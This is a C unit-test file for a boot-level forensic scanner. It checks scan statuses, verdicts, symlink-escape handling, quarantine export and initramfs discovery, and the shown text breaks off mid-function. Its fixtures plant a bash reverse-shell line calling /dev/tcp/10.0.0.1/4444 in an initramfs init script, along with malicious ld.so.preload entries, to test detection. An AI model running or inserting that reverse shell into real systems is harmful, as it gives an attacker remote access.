/**
 * @file test_forensic_scan.c
 * @brief Unit tests for the scan orchestrator: honest statuses and verdicts.
 */
#define _GNU_SOURCE
#include "test_framework.h"
#include "forensic_scan.h"
#include "hive_fixture.h"

#include <stdio.h>
#include <stdlib.h>
#include <sched.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <unistd.h>

static char g_root[] = "/tmp/test_bootle_scan_XXXXXX";

static void mk(const char *rel) {
    char p[256];
    snprintf(p, sizeof(p), "%s/%s", g_root, rel);
    mkdir(p, 0700);
}

static void build_rootfs(void) {
    mk("etc");
    mk("lib");
    mk("lib/modules");
    mk("boot");
    mk("boot/efi");
    char p[256];
    snprintf(p, sizeof(p), "%s/etc/ld.so.preload", g_root);
    FILE *fp = fopen(p, "w");
    if (fp) fclose(fp);
}

static void test_rootfs_dir_scan(void) {
    TEST_START("test_rootfs_dir_scan");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->mount_err, BOOTLE_OK, "rootfs_dir needs no mount");
    ASSERT_TRUE(!r->mounted, "rootfs_dir must not be mounted");
    ASSERT_INT_EQ(r->status[SCAN_MOD_MBR], SCAN_STATUS_SKIPPED, "MBR skipped without raw device");
    ASSERT_INT_EQ(r->status[SCAN_MOD_INITRAMFS], SCAN_STATUS_NA, "Initramfs n/a when absent");
    ASSERT_INT_EQ(r->status[SCAN_MOD_PRELOAD], SCAN_STATUS_OK, "Preload must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_KERNEL], SCAN_STATUS_OK, "Kernel must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_NA, "Empty boot/efi and no raw device: UEFI n/a");
    ASSERT_STR_EQ(r->note[SCAN_MOD_UEFI], "no EFI system partition found", "UEFI skip reason");
    ASSERT_STR_EQ(r->esp_dev, "", "No ESP recorded");
    ASSERT_INT_EQ(r->total_threats, 0, "Empty rootfs has no threats");
    ASSERT_INT_EQ(r->verdict, SCAN_VERDICT_INCOMPLETE, "MBR skipped (no raw device): INCOMPLETE, never CLEAN");
    ASSERT_TRUE(!r->firmware_ran, "rootfs-only scan must not audit host firmware");

    forensic_case_summary_t sum;
    forensic_scan_fill_case_summary(r, "CASE-T", "tester", &sum);
    ASSERT_STR_EQ(sum.verdict, "INCOMPLETE", "Summary verdict");
    ASSERT_STR_EQ(sum.module_status[SCAN_MOD_MBR], "SKIPPED", "Summary module status");
    ASSERT_TRUE(!sum.firmware_ran, "Summary firmware_ran copied");
    ASSERT_STR_EQ(sum.target_os, r->target_os, "Summary target OS copied");
    free(r);
    TEST_PASS("test_rootfs_dir_scan");
}

/* Minimal signed-shaped PE32+ (copied from test_uefi_analyzer.c build_pe): headers 0x200, one 0x100 section, 0x80 cert table. */
static size_t build_pe(uint8_t *b, size_t cap) {
    memset(b, 0, cap);
    b[0] = 'M'; b[1] = 'Z'; b[0x3C] = 0x80;
    b[0x80] = 'P'; b[0x81] = 'E';
    size_t coff = 0x84, opt = coff + 20;
    b[coff] = 0x64; b[coff + 1] = 0x86;
    b[coff + 2] = 1;                               // NumberOfSections
    b[coff + 16] = 0xF0;                           // SizeOfOptionalHeader
    b[opt] = 0x0b; b[opt + 1] = 0x02;
    b[opt + 60] = 0x00; b[opt + 61] = 0x02;        // SizeOfHeaders = 0x200
    b[opt + 64] = 0x11; b[opt + 65] = 0x22;        // CheckSum
    b[opt + 68] = 10;
    b[opt + 108] = 16;                             // NumberOfRvaAndSizes
    size_t sect = opt + 0xF0;
    b[sect + 17] = 0x01;                           // SizeOfRawData = 0x100
    b[sect + 21] = 0x02;                           // PointerToRawData = 0x200
    for (size_t i = 0x200; i < 0x300; i++) b[i] = (uint8_t)i;
    size_t dir = opt + 112 + 32;
    b[dir + 1] = 0x03;                             // cert table at file offset 0x300
    b[dir + 4] = 0x80;
    memset(b + 0x300, 0xC5, 0x80);
    return 0x380;
}

static void test_rootfs_esp_used(void) {
    TEST_START("test_rootfs_esp_used");
    mk("boot/efi/EFI");
    mk("boot/efi/EFI/BOOT");
    uint8_t pe[0x400];
    size_t len = build_pe(pe, sizeof(pe));
    char p[256];
    snprintf(p, sizeof(p), "%s/boot/efi/EFI/BOOT/BOOTX64.EFI", g_root);
    FILE *fp = fopen(p, "wb");
    ASSERT_TRUE(fp != NULL, "Create BOOTX64.EFI");
    size_t wr = fwrite(pe, 1, len, fp);
    fclose(fp);
    ASSERT_TRUE(wr == len, "Write BOOTX64.EFI");

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_OK, "UEFI runs on the rootfs ESP");
    ASSERT_INT_EQ(r->uefi.efi_files_scanned, 1, "One EFI file scanned");
    size_t n = strlen(r->esp_dev);
    ASSERT_TRUE(n >= 9 && strcmp(r->esp_dev + n - 9, "/boot/efi") == 0, "esp_dev is <root>/boot/efi");
    free(r);
    unlink(p);
    TEST_PASS("test_rootfs_esp_used");
}

/* A target /boot/efi -> <outside dir> is resolved inside the root, so files outside the target are never scanned. */
static void test_rootfs_esp_symlink_escape(void) {
    TEST_START("test_rootfs_esp_symlink_escape");
    char out[] = "/tmp/test_bootle_outesp_XXXXXX";
    ASSERT_TRUE(mkdtemp(out) != NULL, "Create outside ESP");
    char p[256], efi[300], link[300];
    snprintf(p, sizeof(p), "%s/EFI", out);
    mkdir(p, 0700);
    snprintf(efi, sizeof(efi), "%s/EFI/BOOTX64.EFI", out);
    uint8_t pe[0x400];
    size_t len = build_pe(pe, sizeof(pe));
    FILE *fp = fopen(efi, "wb");
    ASSERT_TRUE(fp != NULL, "Create outside BOOTX64.EFI");
    size_t wr = fwrite(pe, 1, len, fp);
    fclose(fp);
    ASSERT_TRUE(wr == len, "Write outside BOOTX64.EFI");
    snprintf(link, sizeof(link), "%s/boot/efi", g_root);
    rmdir(link);
    ASSERT_TRUE(symlink(out, link) == 0, "Plant /boot/efi -> outside");

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->uefi.efi_files_scanned, 0, "Outside EFI file not scanned");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_NA, "Escaping /boot/efi: no ESP");
    ASSERT_STR_EQ(r->esp_dev, "", "No ESP recorded");
    free(r);
    unlink(link);
    mkdir(link, 0700);
    unlink(efi);
    rmdir(p);
    rmdir(out);
    TEST_PASS("test_rootfs_esp_symlink_escape");
}

/* A root path past the old 118-char cut: esp_dev keeps the whole <root>/boot/efi. */
static void test_long_root_esp_dev(void) {
    TEST_START("test_long_root_esp_dev");
    char root[400], cmd[1024], efi[512];
    snprintf(root, sizeof(root), "%s/%s/%s", g_root, "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
             "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb");
    snprintf(cmd, sizeof(cmd), "mkdir -p '%s/boot/efi/EFI/BOOT'", root);
    ASSERT_INT_EQ(system(cmd), 0, "Create long root");
    snprintf(efi, sizeof(efi), "%s/boot/efi/EFI/BOOT/BOOTX64.EFI", root);
    uint8_t pe[0x400];
    size_t len = build_pe(pe, sizeof(pe));
    FILE *fp = fopen(efi, "wb");
    ASSERT_TRUE(fp != NULL && fwrite(pe, 1, len, fp) == len, "Write BOOTX64.EFI");
    fclose(fp);

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    char want[512];
    snprintf(want, sizeof(want), "%s/boot/efi", root);
    ASSERT_TRUE(strlen(want) > 118, "Root is past the old cut");
    ASSERT_STR_EQ(r->esp_dev, want, "esp_dev is the full path");
    ASSERT_TRUE(r->esp_is_dir, "esp_dev is a directory");
    free(r);
    snprintf(cmd, sizeof(cmd), "rm -rf '%s/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa'", g_root);
    ASSERT_INT_EQ(system(cmd), 0, "Remove long root");
    TEST_PASS("test_long_root_esp_dev");
}

static void test_unreadable_partition_table(void) {
    TEST_START("test_unreadable_partition_table");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run("/nonexistent/disk", NULL, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_ERROR, "Unreadable partition table: UEFI error");
    ASSERT_TRUE(strncmp(r->note[SCAN_MOD_UEFI], "cannot read partition table:", 28) == 0, "UEFI error reason");
    ASSERT_INT_EQ(r->verdict, SCAN_VERDICT_INCOMPLETE, "UEFI error must be INCOMPLETE");
    ASSERT_TRUE(r->firmware_ran, "Device mode must audit host firmware");
    ASSERT_INT_EQ(r->total_threats, 0, "Firmware findings never count as disk threats");
    free(r);
    TEST_PASS("test_unreadable_partition_table");
}

/* A regular file stands in for the disk: mounting it fails, but it is hashed before and after. */
static void test_head_hash_unchanged(void) {
    TEST_START("test_head_hash_unchanged");
    char img[300];
    snprintf(img, sizeof(img), "%s/disk.img", g_root);
    FILE *fp = fopen(img, "w");
    ASSERT_TRUE(fp != NULL, "Create image");
    fputs("not a filesystem", fp);
    fclose(fp);
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(img, NULL, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ((int)strlen(r->head_before), 64, "Hashed before the scan");
    ASSERT_STR_EQ(r->head_after, r->head_before, "Scan must not change the first 1 MiB");
    forensic_case_summary_t sum;
    forensic_scan_fill_case_summary(r, "CASE-H", "tester", &sum);
    ASSERT_STR_EQ(sum.head_before, r->head_before, "Summary carries the hash");
    free(r);
    TEST_PASS("test_head_hash_unchanged");
}

static void test_mount_failure_never_clean(void) {
    TEST_START("test_mount_failure_never_clean");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run("/nonexistent/dev", NULL, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_TRUE(r->mount_err != BOOTLE_OK, "Mounting a nonexistent device must fail");
    ASSERT_TRUE(!r->mounted, "Nothing mounted");
    ASSERT_INT_EQ(r->status[SCAN_MOD_UEFI], SCAN_STATUS_ERROR, "UEFI error without rootfs");
    ASSERT_INT_EQ(r->status[SCAN_MOD_KERNEL], SCAN_STATUS_ERROR, "Kernel error without rootfs");
    ASSERT_INT_EQ(r->status[SCAN_MOD_INITRAMFS], SCAN_STATUS_ERROR, "Initramfs error without rootfs");
    ASSERT_INT_EQ(r->status[SCAN_MOD_PRELOAD], SCAN_STATUS_ERROR, "Preload error without rootfs");
    ASSERT_INT_EQ(r->status[SCAN_MOD_MBR], SCAN_STATUS_ERROR, "MBR error on missing device");
    ASSERT_INT_EQ(r->verdict, SCAN_VERDICT_INCOMPLETE, "Failed mount must be INCOMPLETE");
    free(r);
    TEST_PASS("test_mount_failure_never_clean");
}

static void test_all_disabled(void) {
    TEST_START("test_all_disabled");
    bool enabled[SCAN_MOD_COUNT] = {false};
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, enabled, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    for (int i = 0; i < SCAN_MOD_COUNT; i++) {
        ASSERT_INT_EQ(r->status[i], SCAN_STATUS_SKIPPED, "Disabled module must be SKIPPED");
    }
    ASSERT_INT_EQ(r->verdict, SCAN_VERDICT_INCOMPLETE, "Nothing ran -> INCOMPLETE");
    free(r);
    TEST_PASS("test_all_disabled");
}

static void test_highest_severity(void) {
    TEST_START("test_highest_severity");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    forensic_case_summary_t sum;
    r->mbr.threats_detected = 1;
    r->mbr.findings[0].severity = SEVERITY_MEDIUM;
    r->total_threats = 1;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "MEDIUM", "A lone MEDIUM finding is reported as MEDIUM");
    r->kernel.threats_detected = 1;
    r->kernel.findings[0].severity = SEVERITY_HIGH;
    r->total_threats = 2;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "HIGH", "Highest severity across engines wins");
    r->pkg.threats_detected = 1;
    r->pkg.findings[0].severity = SEVERITY_MEDIUM;
    r->total_threats = 3;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "HIGH", "A MEDIUM package config change does not outrank HIGH");
    r->pkg.findings[0].severity = SEVERITY_CRITICAL;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "CRITICAL", "Package tampering is CRITICAL");
    memset(r, 0, sizeof(*r));
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "NONE", "No threats: NONE");
    r->initramfs.threats_detected = r->total_threats = 1;
    r->initramfs.findings[0].severity = SEVERITY_MEDIUM;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "MEDIUM", "A lone MEDIUM initramfs finding (kexec -l) is MEDIUM");
    r->initramfs.findings[0].severity = SEVERITY_CRITICAL;
    forensic_scan_fill_case_summary(r, "CASE-S", "tester", &sum);
    ASSERT_STR_EQ(sum.highest_severity, "CRITICAL", "A reverse shell in the initramfs is CRITICAL");
    free(r);
    TEST_PASS("test_highest_severity");
}

/* MEDIUM-or-lower findings give SUSPICIOUS, one HIGH gives THREATS; findings outrank coverage gaps. */
static void test_suspicious_verdict(void) {
    TEST_START("test_suspicious_verdict");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    for (int i = 0; i < SCAN_MOD_COUNT; i++) r->status[i] = SCAN_STATUS_OK;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_CLEAN, "No findings, all engines ran: CLEAN");
    r->uefi.files_unreadable = 1;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_INCOMPLETE, "An unreadable EFI file is INCOMPLETE, not CLEAN");
    r->uefi.files_unreadable = 0;
    r->winboot.core_unverified = 1;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_INCOMPLETE, "An unverified Windows core file is INCOMPLETE");
    r->winboot.core_unverified = 0;
    r->winboot.threats_detected = 1;
    r->winboot.findings[0].severity = SEVERITY_MEDIUM;
    r->total_threats = 1;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_SUSPICIOUS, "A lone MEDIUM finding is SUSPICIOUS");
    r->status[SCAN_MOD_MBR] = SCAN_STATUS_SKIPPED;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_SUSPICIOUS, "Findings outrank a skipped engine");
    r->mbr.threats_detected = 1;
    r->mbr.findings[0].severity = SEVERITY_HIGH;
    r->total_threats = 2;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_THREATS, "One HIGH finding gives THREATS");
    memset(r, 0, sizeof(*r));
    r->winboot.threats_detected = MAX_WINBOOT_THREATS + 1;
    r->total_threats = MAX_WINBOOT_THREATS + 1;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_THREATS, "Findings past a full array count as THREATS");
    memset(r, 0, sizeof(*r));
    for (int i = 0; i < MAX_MBR_THREATS; i++) r->mbr.findings[i].severity = SEVERITY_MEDIUM;
    r->mbr.threats_detected = r->total_threats = MAX_MBR_THREATS;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_SUSPICIOUS, "A full table of MEDIUM findings is SUSPICIOUS");
    r->mbr.threats_detected = r->total_threats = MAX_MBR_THREATS + 1;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_THREATS, "A dropped MBR finding may be the HIGH one: THREATS");
    memset(r, 0, sizeof(*r));
    for (int i = 0; i < SCAN_MOD_COUNT; i++) r->status[i] = SCAN_STATUS_OK;
    r->pkg.threats_detected = r->total_threats = 1;
    r->pkg.findings[0].severity = SEVERITY_MEDIUM;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_SUSPICIOUS, "A changed package config file is SUSPICIOUS");
    r->pkg.findings[0].severity = SEVERITY_CRITICAL;
    ASSERT_INT_EQ(forensic_scan_verdict(r), SCAN_VERDICT_THREATS, "A changed package binary is THREATS");
    ASSERT_STR_EQ(forensic_scan_verdict_str(SCAN_VERDICT_SUSPICIOUS), "SUSPICIOUS", "Verdict name");
    free(r);
    TEST_PASS("test_suspicious_verdict");
}

/* Findings of every engine flatten into one list in engine order; overflow counts beyond an array are not listed. */
static void test_finding_list(void) {
    TEST_START("test_finding_list");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    scan_finding_t f;
    ASSERT_INT_EQ(forensic_scan_finding_count(r), 0, "Empty report lists nothing");
    ASSERT_TRUE(!forensic_scan_finding(r, 0, &f), "No first finding in an empty report");
    r->mbr.threats_detected = 1;
    snprintf(r->mbr.findings[0].threat_name, sizeof(r->mbr.findings[0].threat_name), "TDL4");
    snprintf(r->mbr.findings[0].target_device, sizeof(r->mbr.findings[0].target_device), "/dev/sda");
    r->mbr.findings[0].sector_lba = 63;
    r->mbr.findings[0].severity = SEVERITY_HIGH;
    r->pkg.threats_detected = MAX_PKG_THREATS + 5;
    snprintf(r->pkg.findings[0].file_path, sizeof(r->pkg.findings[0].file_path), "/usr/bin/ls");
    r->pkg.findings[0].severity = SEVERITY_CRITICAL;
    r->pkg.findings[1].severity = SEVERITY_MEDIUM;
    r->winboot.threats_detected = 1;
    snprintf(r->winboot.findings[0].reason, sizeof(r->winboot.findings[0].reason), "bad signature");
    r->winboot.findings[0].severity = SEVERITY_MEDIUM;
    int n = forensic_scan_finding_count(r);
    ASSERT_INT_EQ(n, 1 + MAX_PKG_THREATS + 1, "Counts only stored findings");
    ASSERT_TRUE(forensic_scan_finding(r, 0, &f), "MBR finding first");
    ASSERT_INT_EQ(f.engine, SCAN_MOD_MBR, "Engine is MBR");
    ASSERT_STR_EQ(f.where, "/dev/sda (LBA 63)", "MBR location names device and LBA");
    ASSERT_INT_EQ(f.severity, SEVERITY_HIGH, "MBR severity kept");
    ASSERT_TRUE(forensic_scan_finding(r, 1, &f), "Package finding second");
    ASSERT_INT_EQ(f.engine, SCAN_MOD_PKG, "Engine is packages");
    ASSERT_INT_EQ(f.severity, SEVERITY_CRITICAL, "Package tampering is CRITICAL");
    ASSERT_STR_EQ(f.hash, "", "No hash when the file is gone");
    ASSERT_TRUE(forensic_scan_finding(r, 2, &f), "Second package finding");
    ASSERT_INT_EQ(f.severity, SEVERITY_MEDIUM, "Package finding keeps its own severity");
    ASSERT_TRUE(forensic_scan_finding(r, n - 1, &f), "Last finding exists");
    ASSERT_INT_EQ(f.engine, SCAN_MOD_WINBOOT, "Windows finding last");
    ASSERT_STR_EQ(f.rule, "bad signature", "Windows reason shown as the rule");
    ASSERT_TRUE(!forensic_scan_finding(r, n, &f), "Nothing past the end");
    ASSERT_TRUE(!forensic_scan_finding(r, -1, &f), "Negative index rejected");
    free(r);
    TEST_PASS("test_finding_list");
}

static void test_invalid_args(void) {
    TEST_START("test_invalid_args");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, NULL, NULL, NULL, NULL, NULL, r), BOOTLE_ERR_INVALID_ARG, "No target is invalid");
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, NULL), BOOTLE_ERR_INVALID_ARG, "NULL out is invalid");
    free(r);
    TEST_PASS("test_invalid_args");
}

static void test_quarantine_export(void) {
    TEST_START("test_quarantine_export");
    char p[256], lib[256], qdir[256];
    snprintf(lib, sizeof(lib), "%s/lib/evil.so", g_root);
    FILE *fp = fopen(lib, "w");
    ASSERT_TRUE(fp != NULL, "Create evil.so");
    fputs("payload", fp);
    fclose(fp);
    snprintf(p, sizeof(p), "%s/etc/ld.so.preload", g_root);
    fp = fopen(p, "w");
    ASSERT_TRUE(fp != NULL, "Write ld.so.preload");
    fputs("/lib/evil.so\n", fp);
    fclose(fp);
    snprintf(qdir, sizeof(qdir), "%s/quarantine", g_root);
    mkdir(qdir, 0700);

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan without quarantine");
    ASSERT_TRUE(r->preload.threats_detected > 0, "Preload entry is a threat");
    ASSERT_STR_EQ(r->quarantine_zip, "", "Quarantine off by default");
    ASSERT_TRUE(r->inspect.len == 7 && memcmp(r->inspect.data, "payload", 7) == 0, "Flagged file captured for Inspect");
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, qdir, NULL, NULL, r), BOOTLE_OK, "Scan with quarantine");
    ASSERT_INT_EQ(r->quarantined, 1, "Flagged library exported");
    struct stat st;
    ASSERT_TRUE(stat(r->quarantine_zip, &st) == 0 && (st.st_mode & 0777) == 0400, "Read-only archive written");
    free(r);
    fp = fopen(p, "w");
    if (fp) fclose(fp);
    unlink(lib);
    TEST_PASS("test_quarantine_export");
}

/* Write <root>/boot/<name> as a one-file newc archive holding init = body. */
static void write_initrd(const char *name, const char *body) {
    uint8_t buf[1024] = {0};
    size_t off = 0;
    const char *names[2] = {"init", "TRAILER!!!"};
    const char *data[2] = {body, ""};
    for (int i = 0; i < 2; i++) {
        char hdr[111];
        size_t ns = strlen(names[i]) + 1, dl = strlen(data[i]);
        snprintf(hdr, sizeof(hdr), "070701%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X%08X", 1U, 0100755U, 0U, 0U,
                 1U, 0U, (unsigned)dl, 0U, 0U, 0U, 0U, (unsigned)ns, 0U);
        memcpy(buf + off, hdr, 110);
        memcpy(buf + off + 110, names[i], ns);
        off = (off + 110 + ns + 3U) & ~(size_t)3U;
        memcpy(buf + off, data[i], dl);
        off = (off + dl + 3U) & ~(size_t)3U;
    }
    char p[512];
    snprintf(p, sizeof(p), "%s/boot/%s", g_root, name);
    FILE *fp = fopen(p, "wb");
    if (fp) {
        fwrite(buf, 1, off, fp);
        fclose(fp);
    }
}

static void rm_boot(const char *name) {
    char p[512];
    snprintf(p, sizeof(p), "%s/boot/%s", g_root, name);
    unlink(p);
}

/* Every distro's naming is found, a symlink to an image is audited once, a finding names its image. */
static void test_initramfs_discovery(void) {
    TEST_START("test_initramfs_discovery");
    static const char BENIGN[] = "#!/bin/sh\nexec switch_root /root /sbin/init\n";
    static const char EVIL[] = "#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n";
    write_initrd("initrd.img-6.1.0-18-amd64", BENIGN);            /* Debian/Ubuntu */
    write_initrd("initramfs-6.8.5-301.fc40.x86_64.img", BENIGN);  /* Fedora/RHEL/Arch */
    write_initrd("initrd-6.4.0-150600.23-default", BENIGN);       /* openSUSE */
    write_initrd("initramfs-lts", EVIL);                          /* Alpine */
    write_initrd("vmlinuz-6.1.0-18-amd64", EVIL);                 /* not an initramfs name */
    char link[512];
    snprintf(link, sizeof(link), "%s/boot/initrd.img", g_root);
    ASSERT_INT_EQ(symlink("initrd.img-6.1.0-18-amd64", link), 0, "initrd.img symlink");
    snprintf(link, sizeof(link), "%s/initrd.img", g_root);
    ASSERT_INT_EQ(symlink("boot/initrd.img-6.1.0-18-amd64", link), 0, "root-level initrd.img symlink");

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_INITRAMFS], SCAN_STATUS_OK, "Initramfs engine ran");
    ASSERT_INT_EQ(r->initramfs.images_audited, 4, "Four distinct images; symlinks deduplicated");
    ASSERT_INT_EQ(r->initramfs.images_skipped, 0, "None past the cap");
    ASSERT_STR_EQ(r->note[SCAN_MOD_INITRAMFS], "4 image(s) audited", "Note counts images");
    ASSERT_TRUE(r->initramfs.threats_detected > 0, "The Alpine image's reverse shell is found");
    for (int i = 0; i < r->initramfs.threats_detected && i < MAX_INITRAMFS_THREATS; i++)
        ASSERT_TRUE(strncmp(r->initramfs.findings[i].file_path, "initramfs-lts:", 14) == 0, "Only the Alpine image is flagged");
    ASSERT_TRUE(r->initramfs.findings[0].severity >= SEVERITY_HIGH, "Reverse shell stays HIGH or above");

    /* Past the cap of 8: the rest are counted, and the scan cannot be CLEAN. */
    rm_boot("initramfs-lts");
    char name[64];
    for (int i = 0; i < 6; i++) {
        snprintf(name, sizeof(name), "initramfs-5.%d.img", i);
        write_initrd(name, BENIGN);
    }
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->initramfs.images_audited, 8, "Cap of 8 images");
    ASSERT_INT_EQ(r->initramfs.images_skipped, 1, "Ninth image counted as skipped");
    ASSERT_STR_EQ(r->note[SCAN_MOD_INITRAMFS], "8 of 9 images audited", "Note shows the gap");
    ASSERT_TRUE(r->verdict != SCAN_VERDICT_CLEAN, "Unaudited image: never CLEAN");
    free(r);

    for (int i = 0; i < 6; i++) {
        snprintf(name, sizeof(name), "initramfs-5.%d.img", i);
        rm_boot(name);
    }
    rm_boot("initrd.img");
    rm_boot("initrd.img-6.1.0-18-amd64");
    rm_boot("initramfs-6.8.5-301.fc40.x86_64.img");
    rm_boot("initrd-6.4.0-150600.23-default");
    rm_boot("vmlinuz-6.1.0-18-amd64");
    unlink(link);
    TEST_PASS("test_initramfs_discovery");
}

/* An absolute symlink must not hand the live system's initrd to the audit. */
static void test_initramfs_symlink_escape(void) {
    TEST_START("test_initramfs_symlink_escape");
    char link[512];
    snprintf(link, sizeof(link), "%s/boot/initramfs-escape.img", g_root);
    ASSERT_INT_EQ(symlink("/etc/passwd", link), 0, "Absolute symlink out of root");
    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, g_root, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Scan must run");
    ASSERT_INT_EQ(r->status[SCAN_MOD_INITRAMFS], SCAN_STATUS_NA, "Escape not followed: no initramfs");
    free(r);
    unlink(link);
    TEST_PASS("test_initramfs_symlink_escape");
}

/* Fedora (root/) and Ubuntu/Arch (@/) Btrfs subvolumes: descend into real subvol dir, never follow symlink. */
static void test_btrfs_subvol_root_descent(void) {
    TEST_START("test_btrfs_subvol_root_descent");
    char top[] = "/tmp/test_bootle_btrfs_XXXXXX";
    ASSERT_TRUE(mkdtemp(top) != NULL, "Create btrfs top-level dir");
    char p[512];
    snprintf(p, sizeof(p), "%s/root", top);
    ASSERT_INT_EQ(mkdir(p, 0700), 0, "mkdir root subvol");
    snprintf(p, sizeof(p), "%s/root/etc", top);
    ASSERT_INT_EQ(mkdir(p, 0700), 0, "mkdir root/etc");
    snprintf(p, sizeof(p), "%s/root/lib", top);
    ASSERT_INT_EQ(mkdir(p, 0700), 0, "mkdir root/lib");
    snprintf(p, sizeof(p), "%s/root/lib/modules", top);
    ASSERT_INT_EQ(mkdir(p, 0700), 0, "mkdir root/lib/modules");
    snprintf(p, sizeof(p), "%s/root/etc/ld.so.preload", top);
    FILE *fp = fopen(p, "w");
    ASSERT_TRUE(fp != NULL, "write root/etc/ld.so.preload");
    fprintf(fp, "/tmp/evil_hook.so\n");
    fclose(fp);

    forensic_scan_report_t *r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, top, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Btrfs subvol scan runs");
    size_t n = strlen(r->scan_root);
    ASSERT_TRUE(n >= 5 && strcmp(r->scan_root + n - 5, "/root") == 0, "scan_root descended into /root subvol");
    ASSERT_INT_EQ(r->preload.threats_detected, 1, "Preload scanner found hook inside Btrfs root subvol");
    ASSERT_TRUE(strstr(r->note[SCAN_MOD_PKG], "rpm") != NULL, "Package skip note mentions rpm");
    free(r);

    /* Symlinked subvol name must NOT be followed. */
    char symtop[] = "/tmp/test_bootle_btrsym_XXXXXX";
    ASSERT_TRUE(mkdtemp(symtop) != NULL, "Create symlink btrfs top dir");
    snprintf(p, sizeof(p), "%s/root", symtop);
    ASSERT_INT_EQ(symlink("/", p), 0, "Plant root -> / symlink");
    r = calloc(1, sizeof(*r));
    ASSERT_INT_EQ(forensic_scan_run(NULL, symtop, NULL, NULL, NULL, NULL, r), BOOTLE_OK, "Symlink subvol scan runs");
    ASSERT_STR_EQ(r->scan_root, symtop, "Symlinked Btrfs subvol must not be followed");
    free(r);

    char cmd[512];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s' '%s'", top, symtop);
    if (system(cmd) != 0) fprintf(stderr, "warning: cleanup failed\n");
